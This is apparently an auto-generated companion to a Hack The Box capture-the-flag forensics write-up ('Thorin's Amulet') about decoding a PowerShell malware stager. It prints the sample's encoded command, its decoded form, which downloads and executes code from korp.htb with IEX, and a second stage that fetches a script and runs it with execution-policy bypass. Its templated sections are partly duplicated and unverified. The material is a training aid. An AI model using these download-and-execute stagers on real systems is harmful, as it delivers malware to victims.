# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0ED644A10E2B57B`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: forensics/Thorins Amulet/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Thorins%20Amulet/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Thorin’s Amulet 20th January 2025 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Very Easy

## Concept

Thorin’s Amulet 20th January 2025 Prepared By: Nauten Challenge Author(s): Nauten Difficulty: Very Easy

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Familiarity with analyzing Powershell code
- Familiarity with basic encoding operations

## Tools

curl, file, cyberchef, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
function qt4PO {
    if ($env:COMPUTERNAME -ne "WORKSTATION-DM-0043") {
        exit
    }
    powershell.exe -NoProfile -NonInteractive -EncodedCommand "SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQpLkRvd25sb2FkU3RyaW5nKCJodHRwOi8va29ycC5odGIvdXBkYXRlIik="
}
qt4PO
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
IEX (New-Object Net.WebClient).DownloadString("http://korp.htb/update")
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
echo " korp.htb" >> /etc/hosts
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
DOCKER_PORT=5000 && curl http://korp.htb:$DOCKER_PORT/update
function aqFVaq {
    Invoke-WebRequest -Uri "http://korp.htb/a541a" -Headers @{"X-ST4G3R-KEY"="5337d322906ff18afedc1edc191d325d"} -Method GET -OutFile a541a.ps1
    powershell.exe -exec Bypass -File "a541a.ps1"
}
aqFVaq
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
Invoke-WebRequest -Uri "http://korp.htb/a541a" -Headers @{"X-ST4G3R-KEY"="5337d322906ff18afedc1edc191d325d"} -Method GET -OutFile a541a.ps1
powershell.exe -exec Bypass -File "a541a.ps1"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
curl -H "X-ST4G3R-KEY: 5337d322906ff18afedc1edc191d325d" http://korp.htb:$DOCKER_PORT/a541a
$a35 = "..snip.."
($a35-split"(..)"|?{$_}|%{[char][convert]::ToInt16($_,16)}) -join ""
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `forensics/Thorins Amulet/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Thorins%20Amulet/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
